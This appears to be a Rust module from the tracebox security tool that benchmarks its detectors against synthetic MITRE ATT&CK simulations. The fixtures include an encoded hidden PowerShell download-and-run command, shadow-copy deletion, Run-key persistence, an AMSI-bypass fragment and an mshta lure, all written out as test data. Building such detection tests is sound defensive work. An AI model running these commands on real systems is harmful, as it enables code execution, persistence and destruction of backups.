//! Wave 4 (`F20`): `tracebox bench --atomic` MITRE ATT&CK Self-Scorecard.
//!
//! Runs temp-directory-isolated synthetic simulations across 11+ MITRE ATT&CK
//! techniques + negative benign controls using tracebox's genuine in-process
//! detection engines (`LiveSigmaEngine`, `YaraXEngine`, `InlineMlEngine`,
//! `CredentialVaultGuard` + `Profile 99`, `wire_dpi::match_ja4_threat`,
//! `byovd::match_loldriver`, `surveillance_guard`, `memory_yara`, `SensorBackendManager`).
//!
//! Zero mutations to host files, Windows Firewall/WFP, Mullvad, Registry, or live `tracebox.db`.

use std::path::PathBuf;
use std::time::Instant;

use serde_json::json;

use crate::engine::allowlist::AllowlistEngine;
use crate::engine::byovd::match_loldriver;
use crate::engine::credential_guard::CredentialVaultGuard;
use crate::engine::memory_yara::{looks_like_inline_patch_bytes, YaraXEngine};
use crate::engine::ml_classifier::InlineMlEngine;
use crate::engine::process_integrity::ProcessIntegrityGate;
use crate::engine::sensor_backend::SensorBackendManager;
use crate::engine::sigma::LiveSigmaEngine;
use crate::engine::surveillance_guard::{classify_crypto_address, detect_clickfix_lure};
use crate::engine::types::{
    utc_now_iso, AtomicBenchReport, AtomicBenchRequest, AtomicTechniqueResult, EtwEventPayload,
    NormalizedEtwEvent, SecuritySaclEvent,
};
use crate::engine::wire_dpi::match_ja4_threat;

struct BenchTempDir(PathBuf);

impl BenchTempDir {
    fn new() -> Result<Self, String> {
        let dir = std::env::temp_dir().join(format!(
            "tracebox_atomic_bench_{}",
            uuid::Uuid::new_v4().simple()
        ));
        std::fs::create_dir_all(&dir)
            .map_err(|e| format!("Failed to create isolated bench temp dir: {e}"))?;
        Ok(Self(dir))
    }
}

impl Drop for BenchTempDir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

pub fn run_atomic_benchmark(
    sensor_backend: Option<&SensorBackendManager>,
    request: Option<&AtomicBenchRequest>,
) -> Result<AtomicBenchReport, (u16, String)> {
    let suite_t0 = Instant::now();

    let iterations = match request.and_then(|r| r.iterations) {
        Some(0) => {
            return Err((
                400,
                "Benchmark 'iterations' must be >= 1".to_string(),
            ));
        }
        Some(n) => n.clamp(1, 5),
        None => 1,
    };

    let filter_set: Option<Vec<String>> = request
        .and_then(|r| r.techniques.as_ref())
        .map(|list| {
            list.iter()
                .map(|s| s.trim().to_ascii_uppercase())
                .filter(|s| !s.is_empty())
                .collect::<Vec<_>>()
        })
        .filter(|v| !v.is_empty());

    let tmp = BenchTempDir::new().map_err(|e| (500, e))?;
    let sigma = LiveSigmaEngine::new(None);
    let yarax = YaraXEngine::new(None).map_err(|e| (500, e))?;
    let ml = InlineMlEngine::new();
    let allowlist = AllowlistEngine::new(tmp.0.join("allowlist.json"));
    let integrity = ProcessIntegrityGate::new();

    let want = |tid: &str| -> bool {
        match &filter_set {
            None => true,
            Some(list) => list.iter().any(|f| {
                tid.to_ascii_uppercase() == *f
                    || tid.to_ascii_uppercase().contains(f)
                    || f.contains(&tid.to_ascii_uppercase())
            }),
        }
    };

    let mut results: Vec<AtomicTechniqueResult> = Vec::new();

    for _iter in 0..iterations {
        results.clear();

        // 1. T1059.001 — Encoded PowerShell (Inline INT8 ML + Sigma)
        if want("T1059.001") {
            let t0 = Instant::now();
            let mal_cmd = "powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBlAHgAYQBtAHAAbABlAC4AaQBuAHYAYQBsAGkAZAAvAHAAYQB5AGwAbwBhAGQALgBwAHMAMQAnACkA";
            let ml_res = ml.classify_cmdline(mal_cmd, Some(9001), Some("powershell.exe"));
            let sig_hits = sigma.evaluate_events(
                &[json!({
                    "id": "bench_t1059_001",
                    "event_id": 1,
                    "image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "command_line": mal_cmd,
                    "pid": 9001
                })],
                "sysmon",
            );
            let fp_check = ml.classify_cmdline("svchost.exe -k netsvcs -p", Some(800), Some("svchost.exe"));
            let fp = u64::from(fp_check.malicious);
            let detected = ml_res.malicious && sig_hits.iter().any(|h| h.rule_id == "tracebox-sigma-003");
            results.push(AtomicTechniqueResult {
                technique_id: "T1059.001".into(),
                name: "Encoded PowerShell Execution & Deobfuscation".into(),
                tactic: "Execution".into(),
                detected,
                mttd_ms: t0.elapsed().as_secs_f64() * 1000.0,
                false_positives: fp,
                detail: format!(
                    "INT8 score={:.2}, Sigma hits={}",
                    ml_res.score,
                    sig_hits.len()
                ),
            });
        }

        // 2. T1555.003 — Profile 99 Zero-Trust Honey Browser Vault (temp-dir isolated)
        if want("T1555.003") {
            let p99_base = tmp.0.join("chrome_honey_bench");
            let local_root = tmp.0.join("local");
            let roaming_root = tmp.0.join("roaming");
            let guard = CredentialVaultGuard::new_with_roots(
                tmp.0.join("cg_bench.json"),
                &tmp.0,
                &local_root,
                &roaming_root,
            );
            let _ = guard.update_config(crate::engine::types::CredentialVaultConfigUpdate {
                enabled: Some(true),
                auto_suspend_unauthorized: Some(false),
            });
            let armed_ok = guard.arm_profile99_in_dir(&p99_base, "chrome").is_ok();
            let honey_login = p99_base.join("Profile 99").join("Login Data");
            let t0 = Instant::now();
            let sacl_ev = SecuritySaclEvent {
                id: "bench_p99_4663".into(),
                event_id: 4663,
                timestamp: utc_now_iso(),
                pid: Some(9002),
                process_name: "stealer_sim.exe".into(),
                object_name: honey_login.to_string_lossy().into_owned(),
                ..Default::default()
            };
            let alert = guard.evaluate_sacl_event_with_gate(
                &sacl_ev,
                std::process::id(),
                &allowlist,
                &|_| ("UNSIGNED".to_string(), String::new()),
                Some(&integrity),
            );
            // Negative control: unrelated non-vault temp file
            let benign_sacl = SecuritySaclEvent {
                id: "bench_p99_benign".into(),
                event_id: 4663,
                timestamp: utc_now_iso(),
                pid: Some(9003),
                process_name: "notepad.exe".into(),
                object_name: tmp.0.join("notes.txt").to_string_lossy().into_owned(),
                ..Default::default()
            };
            let fp = u64::from(
                guard
                    .evaluate_sacl_event_with_gate(
                        &benign_sacl,
                        std::process::id(),
                        &allowlist,
                        &|_| ("VALID_SIGNED".to_string(), "Microsoft Windows".to_string()),
                        Some(&integrity),
                    )
                    .is_some(),
            );
            results.push(AtomicTechniqueResult {
                technique_id: "T1555.003".into(),
                name: "Unlinked Profile 99 Honey Vault Access".into(),
                tactic: "Credential Access".into(),
                detected: armed_ok && alert.is_some(),
                mttd_ms: t0.elapsed().as_secs_f64() * 1000.0,
                false_positives: fp,
                detail: "Temp-isolated Profile 99 SQLite honey vault + SACL 4663 evaluation".into(),
            });
        }

        // 3. T1055 / T1620 — Reflective PE / YARA-X In-Memory Payload
        if want("T1055") || want("T1620") {
            let t0 = Instant::now();
            let payload = b"MZ\x90\x00ReflectiveLoader VirtualAllocEx NtCreateThreadEx";
            let matches = yarax.scan_bytes(payload, "bench://mem_region", Some(9004));
            let benign = yarax.scan_bytes(b"Normal UTF-8 application configuration text.", "bench://benign", Some(9005));
            results.push(AtomicTechniqueResult {
                technique_id: "T1620".into(),
                name: "Reflective DLL / In-Memory YARA-X Payload".into(),
                tactic: "Defense Evasion".into(),
                detected: !matches.is_empty(),
                mttd_ms: t0.elapsed().as_secs_f64() * 1000.0,
                false_positives: benign.len() as u64,
                detail: format!("YARA-X RAM rule matches={}", matches.len()),
            });
        }

        // 4. T1071.001 — C2 JA4 Fingerprint Threat Match
        if want("T1071.001") {
            let t0 = Instant::now();
            let hit = match_ja4_threat("t13i131000_f57a46bbacb6_e5627efa2ab1");
            let benign = match_ja4_threat("t13d151600_8daaf6152771_b0da82dd1658");
            results.push(AtomicTechniqueResult {
                technique_id: "T1071.001".into(),
                name: "Malicious TLS JA4 C2 Fingerprint Match".into(),
                tactic: "Command and Control".into(),
                detected: hit.is_some(),
                mttd_ms: t0.elapsed().as_secs_f64() * 1000.0,
                false_positives: u64::from(benign.is_some()),
                detail: hit.unwrap_or("no_match").to_string(),
            });
        }

        // 5. T1568.002 / T1071.004 — High-Entropy DNS Tunneling
        if want("T1568.002") || want("T1071.004") || want("T1048") {
            let t0 = Instant::now();
            let mal_hits = sigma.evaluate_events(
                &[json!({
                    "id": "bench_dns_tunnel",
                    "event_id": 22,
                    "query_name": "7a4f9c2e1b8d3f6a0e5c7b9d2a.tunnel.invalid",
                    "image": r"C:\Windows\System32\powershell.exe"
                })],
                "sysmon",
            );
            let benign_hits = sigma.evaluate_events(
                &[json!({
                    "id": "bench_dns_benign",
                    "event_id": 22,
                    "query_name": "www.microsoft.com",
                    "image": r"C:\Program Files\Google\Chrome\Application\chrome.exe"
                })],
                "sysmon",
            );
            results.push(AtomicTechniqueResult {
                technique_id: "T1568.002".into(),
                name: "High-Entropy DNS Tunneling & DGA Detection".into(),
                tactic: "Exfiltration".into(),
                detected: mal_hits.iter().any(|h| h.rule_id == "tracebox-sigma-016"),
                mttd_ms: t0.elapsed().as_secs_f64() * 1000.0,
                false_positives: benign_hits.len() as u64,
                detail: format!("Sigma DNS entropy hits={}", mal_hits.len()),
            });
        }

        // 6. T1547.001 — Registry Run-Key Persistence
        if want("T1547.001") {
            let t0 = Instant::now();
            let hits = sigma.evaluate_events(
                &[json!({
                    "id": "bench_reg_run",
                    "event_id": 1,
                    "image": r"C:\Windows\System32\reg.exe",
                    "command_line": r#"reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Updater /d C:\Temp\evil.exe"#
                })],
                "sysmon",
            );
            let fp_hits = sigma.evaluate_events(
                &[json!({
                    "id": "bench_reg_benign",
                    "event_id": 1,
                    "image": r"C:\Windows\System32\reg.exe",
                    "command_line": r#"reg.exe query HKLM\Software\Microsoft\Windows\CurrentVersion\Run"#
                })],
                "sysmon",
            );
            results.push(AtomicTechniqueResult {
                technique_id: "T1547.001".into(),
                name: "Registry Run-Key Persistence Command".into(),
                tactic: "Persistence".into(),
                detected: hits.iter().any(|h| h.rule_id == "tracebox-sigma-010"),
                mttd_ms: t0.elapsed().as_secs_f64() * 1000.0,
                false_positives: fp_hits.len() as u64,
                detail: "Sigma tracebox-sigma-010 Run/RunOnce write detection".into(),
            });
        }

        // 7. T1562.001 — AMSI Bypass & Inline Hook Patch Detection
        if want("T1562.001") {
            let t0 = Instant::now();
            let hits = sigma.evaluate_events(
                &[json!({
                    "id": "bench_amsi_bypass",
                    "event_id": 4104,
                    "ScriptBlockText": "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')"
                })],
                "powershell",
            );
            let patch_detected = looks_like_inline_patch_bytes(&[0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3]);
            let benign_prologue = looks_like_inline_patch_bytes(&[0x48, 0x89, 0x5C, 0x24, 0x08]);
            results.push(AtomicTechniqueResult {
                technique_id: "T1562.001".into(),
                name: "AMSI Reflection & Inline Patch Defense Evasion".into(),
                tactic: "Defense Evasion".into(),
                detected: hits.iter().any(|h| h.rule_id == "tracebox-sigma-005") && patch_detected,
                mttd_ms: t0.elapsed().as_secs_f64() * 1000.0,
                false_positives: u64::from(benign_prologue),
                detail: "Sigma ScriptBlock 4104 + x64 AMSI stub verification".into(),
            });
        }

        // 8. T1115 / T1056 — Crypto-Clipper & ClickFix Lure Classification
        if want("T1115") || want("T1056") {
            let t0 = Instant::now();
            let crypto = classify_crypto_address("bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh");
            let clickfix = detect_clickfix_lure("mshta.exe https://verify.invalid/check.hta # CAPTCHA verification");
            let benign_c = classify_crypto_address("hello_world_invoice_2026");
            let benign_l = detect_clickfix_lure("Meeting notes for quarterly security review");
            let fp = u64::from(benign_c.is_some()) + u64::from(benign_l.is_some());
            results.push(AtomicTechniqueResult {
                technique_id: "T1115".into(),
                name: "Clipboard Crypto-Clipper & ClickFix Lure Shield".into(),
                tactic: "Collection".into(),
                detected: crypto.is_some() && clickfix.is_some(),
                mttd_ms: t0.elapsed().as_secs_f64() * 1000.0,
                false_positives: fp,
                detail: format!("crypto={:?}, clickfix={:?}", crypto.map(|c| c.as_str()), clickfix),
            });
        }

        // 9. T1014 — BYOVD LOLDrivers.io Vulnerable Driver Match
        if want("T1014") {
            let t0 = Instant::now();
            let lol = match_loldriver(
                "rtcore64.sys",
                Some("RTCore64.sys"),
                Some("01aa278b07b58dc46c84bd0b1b5c8e9ee4e62ea0bf7a695862444af32e87f1fd"),
                r"C:\Temp\rtcore64.sys",
            );
            let benign = match_loldriver(
                "ntfs.sys",
                Some("ntfs.sys"),
                Some("0000000000000000000000000000000000000000000000000000000000000000"),
                r"C:\Windows\System32\drivers\ntfs.sys",
            );
            results.push(AtomicTechniqueResult {
                technique_id: "T1014".into(),
                name: "BYOVD LOLDrivers.io Vulnerable Driver Detection".into(),
                tactic: "Defense Evasion".into(),
                detected: lol.is_some(),
                mttd_ms: t0.elapsed().as_secs_f64() * 1000.0,
                false_positives: u64::from(benign.is_some()),
                detail: lol
                    .map(|(e, conf)| format!("{} ({}, {})", e.id, e.cve, conf))
                    .unwrap_or_else(|| "none".into()),
            });
        }

        // 10. T1033 + T1560.001 — Sigma v2 Temporal Ordered Correlation
        if want("T1033") || want("T1560.001") {
            let t0 = Instant::now();
            let now = chrono::Utc::now();
            let _ = sigma.evaluate_events(
                &[json!({
                    "id": "bench_corr_1",
                    "timestamp": now.to_rfc3339(),
                    "event_id": 1,
                    "image": r"C:\Windows\System32\whoami.exe",
                    "process_name": "whoami.exe",
                    "command_line": "whoami.exe /all"
                })],
                "sysmon",
            );
            let corr_hits = sigma.evaluate_events(
                &[json!({
                    "id": "bench_corr_2",
                    "timestamp": (now + chrono::Duration::seconds(5)).to_rfc3339(),
                    "event_id": 11,
                    "process_name": "whoami.exe",
                    "target_filename": r"C:\Users\Public\staging_bench.zip"
                })],
                "sysmon",
            );
            results.push(AtomicTechniqueResult {
                technique_id: "T1560.001".into(),
                name: "Sigma v2 Temporal-Ordered Recon-to-Staging Correlation".into(),
                tactic: "Collection".into(),
                detected: corr_hits.iter().any(|h| h.rule_id == "tracebox-sigma-v2-002"),
                mttd_ms: t0.elapsed().as_secs_f64() * 1000.0,
                false_positives: 0,
                detail: format!("Sigma v2 correlated hits={}", corr_hits.len()),
            });
        }

        // 11. T1490 — Ransomware Volume Shadow Copy Wipe
        if want("T1490") {
            let t0 = Instant::now();
            let sig_hits = sigma.evaluate_events(
                &[json!({
                    "id": "bench_vss_wipe",
                    "event_id": 1,
                    "image": r"C:\Windows\System32\vssadmin.exe",
                    "command_line": "vssadmin.exe delete shadows /all /quiet"
                })],
                "sysmon",
            );
            let yara_hits = yarax.scan_bytes(
                b"vssadmin delete shadows /all /quiet",
                "bench://vss_cmd",
                Some(9010),
            );
            results.push(AtomicTechniqueResult {
                technique_id: "T1490".into(),
                name: "Ransomware Shadow Copy Inhibition".into(),
                tactic: "Impact".into(),
                detected: sig_hits.iter().any(|h| h.rule_id == "tracebox-sigma-011") && !yara_hits.is_empty(),
                mttd_ms: t0.elapsed().as_secs_f64() * 1000.0,
                false_positives: 0,
                detail: format!("Sigma={} + YARA-X={}", sig_hits.len(), yara_hits.len()),
            });
        }

        // Feed synthetic safety-invariant event through SensorBackendManager so pre-filter counters track bench activity
        if let Some(sb) = sensor_backend {
            let _ = sb.evaluate_etw(&NormalizedEtwEvent {
                ts: utc_now_iso(),
                provider: "PowerShell".into(),
                event_id: 4104,
                opcode: 0,
                pid: 9001,
                tid: 1,
                stack_ips: Vec::new(),
                payload: EtwEventPayload::PowerShellScript {
                    script_block_id: "bench".into(),
                    script_text: "bench".into(),
                    path: String::new(),
                },
            });
        }
    }

    if results.is_empty() {
        return Err((
            400,
            "No matching MITRE ATT&CK techniques in atomic benchmark suite".to_string(),
        ));
    }

    let total_tests = results.len();
    let detected = results.iter().filter(|r| r.detected).count();
    let false_positives: u64 = results.iter().map(|r| r.false_positives).sum();
    let detection_pct = ((detected as f64 / total_tests as f64) * 100.0 * 100.0).round() / 100.0;
    let avg_mttd_ms =
        ((results.iter().map(|r| r.mttd_ms).sum::<f64>() / total_tests as f64) * 1000.0).round()
            / 1000.0;
    let max_mttd_ms =
        ((results.iter().map(|r| r.mttd_ms).fold(0.0f64, f64::max)) * 1000.0).round() / 1000.0;
    let fp_pct = ((false_positives as f64 / total_tests as f64) * 100.0 * 100.0).round() / 100.0;
    let elapsed_ms = ((suite_t0.elapsed().as_secs_f64() * 1000.0) * 100.0).round() / 100.0;
    let passed = detected == total_tests && false_positives == 0 && avg_mttd_ms < 250.0;

    Ok(AtomicBenchReport {
        suite: "tracebox-atomic-mitre-v2.0".to_string(),
        generated_at: utc_now_iso(),
        total_tests,
        total_techniques: total_tests,
        detected,
        detected_count: detected,
        detection_pct,
        avg_mttd_ms,
        max_mttd_ms,
        mttd_ms: avg_mttd_ms,
        false_positives,
        fp_pct,
        passed,
        elapsed_ms,
        sandbox_isolated: true,
        techniques: results,
    })
}

pub fn format_bench_table(report: &AtomicBenchReport) -> String {
    let mut out = String::new();
    out.push_str(&format!(
        "tracebox v2.0 Atomic MITRE ATT&CK Self-Scorecard ({})\n",
        report.suite
    ));
    out.push_str(&format!(
        "Detection: {:.1}% ({}/{}) | Avg MTTD: {:.3} ms | FP: {} ({:.1}%) | Passed: {}\n",
        report.detection_pct,
        report.detected,
        report.total_tests,
        report.avg_mttd_ms,
        report.false_positives,
        report.fp_pct,
        report.passed
    ));
    out.push_str("--------------------------------------------------------------------------------\n");
    for t in &report.techniques {
        out.push_str(&format!(
            "[{}] {:<10} | {:<18} | {:<44} | MTTD={:.3}ms FP={}\n",
            if t.detected { "PASS" } else { "MISS" },
            t.technique_id,
            t.tactic,
            t.name,
            t.mttd_ms,
            t.false_positives
        ));
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn atomic_benchmark_passes_all_techniques_with_zero_fp_and_fast_mttd() {
        let rep = run_atomic_benchmark(None, None).expect("run atomic benchmark");
        assert!(rep.total_tests >= 10, "expected >=10 techniques, got {}", rep.total_tests);
        assert_eq!(rep.detected, rep.total_tests, "missed techniques: {:?}", rep.techniques);
        assert_eq!(rep.false_positives, 0);
        assert_eq!(rep.detection_pct, 100.0);
        assert!(rep.avg_mttd_ms < 250.0);
        assert!(rep.passed);
        assert!(rep.sandbox_isolated);
        let txt = format_bench_table(&rep);
        assert!(txt.contains("T1059.001") && txt.contains("Detection:") && txt.contains("MTTD"));
    }
}
